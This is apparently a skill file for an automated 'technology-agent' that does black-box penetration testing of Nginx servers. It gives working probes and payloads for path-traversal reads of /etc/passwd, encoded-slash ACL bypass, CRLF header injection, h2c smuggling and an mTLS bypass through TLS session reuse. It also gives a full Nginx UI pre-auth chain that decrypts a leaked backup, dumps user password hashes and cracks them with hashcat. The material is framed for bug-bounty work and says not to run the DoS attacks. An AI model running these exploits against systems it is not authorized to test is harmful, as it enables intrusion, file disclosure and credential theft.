---
name: nginx
description: Nginx (reverse proxy / web server) — BLACK-BOX testing. Config-file exposure, alias & try_files path-traversal LFI, proxy_pass encoded-slash ACL bypass, CRLF/response-splitting via $uri, SSI variable injection, raw backend response reading, X-Accel-Redirect, map-default auth bypass, h2c smuggling, and version-gated CVEs (TLS-resumption mTLS bypass, QUIC/Rapid-Reset/mp4 DoS, Nginx-UI pre-auth backup). technology-agent is pointed here when recon fingerprints Nginx.
---

# Nginx (reverse proxy / web server) — black-box

> **Black-box skill.** Everything below is a **remote HTTP/TLS probe** — you never need the server's
> config; the config snippets quoted are only *what makes the target vulnerable*, you probe for the
> *behavior*. Config-review tooling (`gixy-ng`, `nginxpwner`) is **white-box** and only useful if you
> already have the config — out of scope for normal bug-bounty testing, mentioned once at the end.

Nginx is usually a **reverse proxy**, so the highest-yield bugs are **path-normalization / ACL
disagreements** between nginx and its backend, plus LFI from off-by-slash `alias`/`try_files`, config
exposure, CRLF via `$uri`, and version-gated CVEs. **Version is load-bearing** for the CVEs.

## Fingerprint / confirm + version

`Server: nginx/1.x.y` header (often present; may be stripped — then use error-page signatures). Get
the **exact version** for the CVEs. **HTTP/3** is opt-in — look for `Alt-Svc: h3=":443"`.

## Path traversal / LFI

- **Config-file exposure (missing `location /`)** — if `root` points at a sensitive dir and there's no
  root location, request the file directly: `GET /nginx.conf`, `GET /.htpasswd`, access logs, etc.
- **Alias off-by-slash LFI** — `location /imgs { alias /path/images/; }` (no trailing slash on the
  location) resolves `/imgs../flag.txt` → `/path/images/../flag.txt`. Acunetix status tells:
  `alias../`→403, `alias.../`→404, `alias../../../../../`→400 — a 403/400 pattern (not a plain 404) on
  `/<loc>../` signals it.
- **`try_files $uri$args` LFI** — `try_files $uri$args ...` concatenates the raw query into the tested
  path: `GET /?../../../../../../etc/passwd` escapes the root and reads `/etc/passwd`.

## Reverse-proxy path/ACL confusion (the bread-and-butter)

- **`proxy_pass` normalization / encoded-slash** — `location /api/ { proxy_pass http://backend/; }`
  normalizes+strips before the backend sees it: `GET /api/public%2F%2E%2E%2Fsecret` → backend gets
  `/secret` → **ACL bypass** (nginx only exposed `/api/public/*`), cache confusion. Probe:
  ```bash
  curl -i https://t/api/public/info
  curl -i https://t/api/public%2F%2E%2E%2Fsecret     # different upstream route / admin / private object?
  curl -i https://t/api/foo%2F%2E%2E%2F
  ```
- **`merge_slashes off`** — `//` and traversal that the default `on` masked reach the backend → LFI /
  path-confusion; test `//`-doubled and mixed-encoding paths.
- **`map` without a default** — `if ($mapallow = 0){return 403}` with no default value → an
  **undefined** URI under the mapped prefix (`/map-poc/anything`) isn't `0`, so it **bypasses** the deny.
- **Path-restriction bypass** (`location = /admin { deny all; }`) — try the path-confusion tricks
  (encoded slash/dot-segments) to reach the denied route via the backend.

## CRLF / response splitting via `$uri`

`$uri`/`$document_uri` decode `%0d%0a`; if reflected into a header (e.g. `return 302 https://x$uri;`)
you inject headers: `http://t/%0d%0aDetectify:%20clrf`. **Black-box detection** (no config needed):
```
/%20X                → any HTTP code        /%20H                → 400   (H isn't a valid method)
/%20HTTP/1.1%0D%0AXXXX:%20x  → any code      /%20HTTP/1.1%0D%0AHost:%20x → 400
```
A 400 only on the *valid-header* variant means the request line is being split.

## Other black-box primitives

- **SSI variable injection** — user data treated as an nginx variable (SSI module):
  `curl -H 'Referer: bar' 'http://t/foo$http_referer' | grep foobar` → if `foobar` prints, it's evaluating.
- **Raw backend response reading** — `proxy_intercept_errors`/`proxy_hide_header` only apply to *valid*
  requests; a **malformed HTTP request** is forwarded as-is and the backend's **raw response** (secret
  headers, internal errors) is returned unfiltered.
- **`X-Accel-Redirect`** — if you can influence an upstream *response* header (via the app), returning
  `X-Accel-Redirect: /.env` makes nginx internally serve that path → path traversal / file read.
- **h2c smuggling** — if nginx passes `Upgrade`/`Connection` to the backend
  (`proxy_set_header Upgrade $http_upgrade;`), establish an **h2c tunnel** to the upstream and reach
  path-ACL'd routes (`/flag` behind `deny all`) — the `proxy_pass` path does **not** constrain tunneled
  requests. (See the h2c-smuggling technique in agent_tooling / request-smuggling.)

## Version-gated CVEs (fingerprint first)

- **CVE-2025-23419 — TLS-resumption bypass of client-cert (mTLS) auth** (nginx 1.11.4–1.27.3 + OpenSSL,
  shared TLS 1.3 session cache across vhosts). Fully black-box, high value:
  ```bash
  openssl s_client -connect public.example.com:443 -sess_out ticket.pem      # cert-free vhost
  openssl s_client -connect admin.example.com:443  -sess_in  ticket.pem -ign_eof   # mTLS vhost
  ```
  If the second handshake completes **without** a client cert, protected locations are reachable.
- **CVE-2024-31079/32760/34161/35200 — HTTP/3 QUIC** worker crash / memory leak (`ngx_http_v3_module`,
  builds 1.25.0–1.25.5 & 1.26.0; fixed 1.27.0/1.26.1; the leak needs MTU >4096). Recon: `Alt-Svc: h3`,
  UDP/443. **DoS — prove the version/vector, don't run a real crash flood on a live target.**
- **CVE-2023-44487 — HTTP/2 Rapid Reset** DoS (worse when `http2_max_concurrent_streams` /
  `keepalive_requests` are cranked above defaults). DoS — do not actually flood.
- **CVE-2024-7347 — `ngx_http_mp4_module`** worker crash from a crafted MP4 (only if built with mp4 +
  a `mp4;` location). Test upload-to-stream paths as a crash surface — minimally.

## Nginx UI (separate admin panel, not the daemon) — pre-auth backup, CVE < 2.3.3

Fully black-box, high impact. Fingerprint the version from the SPA bundle, then pull the unauth backup
whose response leaks the AES key/IV:
```bash
curl -s http://admin/ | grep -oP 'assets/index-[^"]+\.js'   # -> find version chunk -> const t="2.3.2"
curl -s -D h.txt -o backup.zip http://admin/api/backup      # even if other /api/* are 403
grep -i '^X-Backup-Security:' h.txt                          # base64(key):base64(iv)
```
Decode key/iv (32-byte/16-byte), `openssl enc -aes-256-cbc -d` the archive parts → recover nginx
configs + `nginx-ui.zip` (`app.ini`, `database.db` → `sqlite3 ... 'select name,password from users'` →
`hashcat -m 3200`). Full chain in `scripts/nginxui_backup.sh`. (General lesson: an unauth "encrypted"
export that ships its own decryption material is plaintext disclosure.)

## False positives / impact / white-box note

- A traversal/encoded-slash that returns a normal 404/403 isn't vulnerable — you need the **disclosed
  file/config**, the **bypassed route/response**, or the **injected header** as proof.
- DoS CVEs (QUIC/Rapid-Reset/mp4): confirm the version + vector, **never** run a real DoS on a live
  program.
- **White-box only (skip unless you have the config):** `gixy-ng` / `nginxpwner` statically analyze an
  nginx config for these misconfigs — useful post-LFI or in white-box, not for external testing.

---

Supporting files:
- `payloads/blackbox_probes.txt` — LFI/traversal, encoded-slash ACL bypass, CRLF detection, SSI, map probes
- `scripts/nginxui_backup.sh` — Nginx UI < 2.3.3 pre-auth backup → key/IV → decrypt → creds chain

`technology-agent` reads this file first (recon fingerprints Nginx → dispatch). Heavy fuzzing on the VPS.
